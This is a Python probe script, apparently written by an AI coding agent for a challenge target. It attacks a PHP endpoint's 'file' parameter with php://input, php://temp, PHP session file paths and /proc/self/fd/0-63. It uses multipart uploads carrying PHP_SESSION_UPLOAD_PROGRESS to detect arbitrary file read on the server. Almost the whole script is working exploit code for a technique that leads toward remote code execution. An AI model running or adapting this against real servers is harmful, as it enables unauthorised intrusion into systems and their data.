#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import json
import os
import re
import secrets
import sys
from pathlib import Path
import urllib.error
import urllib.parse
import urllib.request


ROOT = Path(__file__).resolve().parent
URL = sys.argv[1] if len(sys.argv) > 1 else (ROOT / "target_url.txt").read_text().strip()
OUT = ROOT / "probe_multipart_fd.out"


def extract_result(text: str) -> dict | str:
    m = re.search(r'<div id="result">(.*)</div>', text, re.S)
    if not m:
        return text[:300]
    try:
        return json.loads(m.group(1))
    except Exception:
        return m.group(1)[:300]


def post_form(file_value: str, submit: str = "{}", key: str = "x", **kw):
    data = urllib.parse.urlencode({"submit": submit, "key": key, "file": file_value}).encode()
    return post_raw(data, "application/x-www-form-urlencoded", **kw)


def post_raw(data: bytes, ctype: str, cookies: dict[str, str] | None = None):
    headers = {"Content-Type": ctype}
    if cookies:
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
    req = urllib.request.Request(URL, data=data, headers=headers, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            text = r.read().decode("utf-8", "replace")
            status = r.status
    except urllib.error.HTTPError as exc:
        text = exc.read().decode("utf-8", "replace")
        status = exc.code
    return {"status": status, "result": extract_result(text), "prefix": text[:220].replace("\n", "\\n")}


def post_multipart(target: str, upload_bytes: bytes, sessid: str | None = None):
    fields = {
        "submit": "{}",
        "key": "x",
        "file": target,
        "PHP_SESSION_UPLOAD_PROGRESS": "codex-progress-" + secrets.token_hex(4),
    }
    boundary = "----codex" + secrets.token_hex(12)
    chunks: list[bytes] = []
    for name, value in fields.items():
        chunks.append(f"--{boundary}\r\n".encode())
        chunks.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        chunks.append(value.encode() + b"\r\n")
    chunks.append(f"--{boundary}\r\n".encode())
    chunks.append(b'Content-Disposition: form-data; name="upload"; filename="codex.bin"\r\n')
    chunks.append(b"Content-Type: application/octet-stream\r\n\r\n")
    chunks.append(upload_bytes + b"\r\n")
    chunks.append(f"--{boundary}--\r\n".encode())
    body = b"".join(chunks)
    cookies = {}
    if sessid:
        cookies["PHPSESSID"] = sessid
    return post_raw(body, f"multipart/form-data; boundary={boundary}", cookies=cookies)


def main() -> None:
    marker = ("CODEX_UPLOAD_" + secrets.token_hex(12)).encode()
    upload = marker + b"\n" + os.urandom(4096)
    expected_upload_md5 = hashlib.md5(upload).hexdigest()
    lines: list[str] = []
    lines.append(json.dumps({"url": URL, "expected_upload_md5": expected_upload_md5, "marker": marker.decode()}, sort_keys=True))

    base_paths = [
        "php://input",
        "php://temp",
        "php://memory",
        "/tmp/sess_codex_static",
        "/var/lib/php/sessions/sess_codex_static",
        "/proc/self/fd/0",
        "/proc/self/fd/1",
        "/proc/self/fd/2",
    ]
    for path in base_paths:
        lines.append(json.dumps({"kind": "urlencoded", "path": path, **post_form(path)}, sort_keys=True))

    sessid = "codex" + secrets.token_hex(8)
    sess_paths = [
        f"/tmp/sess_{sessid}",
        f"/var/lib/php/sessions/sess_{sessid}",
        "php://input",
    ]
    for path in sess_paths:
        lines.append(json.dumps({"kind": "multipart-session", "path": path, "sessid": sessid, **post_multipart(path, upload, sessid)}, sort_keys=True))

    for fd in range(0, 64):
        path = f"/proc/self/fd/{fd}"
        got = post_multipart(path, upload, sessid)
        hit = isinstance(got["result"], dict) and expected_upload_md5 in got["result"].values()
        lines.append(json.dumps({"kind": "multipart-fd", "fd": fd, "path": path, "upload_md5_hit": hit, **got}, sort_keys=True))
        if hit:
            break

    OUT.write_text("\n".join(lines) + "\n")
    print(OUT)


if __name__ == "__main__":
    main()
